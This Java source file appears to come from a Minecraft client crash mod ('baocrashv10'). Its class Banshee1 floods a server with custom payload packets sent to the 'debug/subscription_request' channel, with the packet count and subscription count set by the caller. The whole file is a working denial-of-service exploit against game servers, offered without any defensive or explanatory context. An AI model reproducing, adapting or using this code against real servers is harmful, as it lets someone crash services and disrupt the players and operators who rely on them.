package com.baosmp.baocrashv10.modules;
import net.minecraft.network.packet.c2s.common.CustomPayloadC2SPacket;
import net.minecraft.network.packet.CustomPayload;
import net.minecraft.util.Identifier;
import io.netty.buffer.Unpooled;
import net.minecraft.network.PacketByteBuf;
import com.baosmp.baocrashv10.helpers.PacketHelper;
public class Banshee1 {
    public record DebugPayload(Identifier id, PacketByteBuf data) implements CustomPayload {
        @Override public Id<? extends CustomPayload> getId() { return new Id<>(id); }
    }
    public static void send(int packets, int subs) {
        PacketByteBuf buf = new PacketByteBuf(Unpooled.buffer());
        buf.writeVarInt(subs); 
        for (int i = 0; i < subs; i++) buf.writeVarInt(0); 
        CustomPayloadC2SPacket pkt = new CustomPayloadC2SPacket(new DebugPayload(Identifier.of("minecraft", "debug/subscription_request"), buf));
        for (int i = 0; i < packets; i++) PacketHelper.send(pkt);
    }
}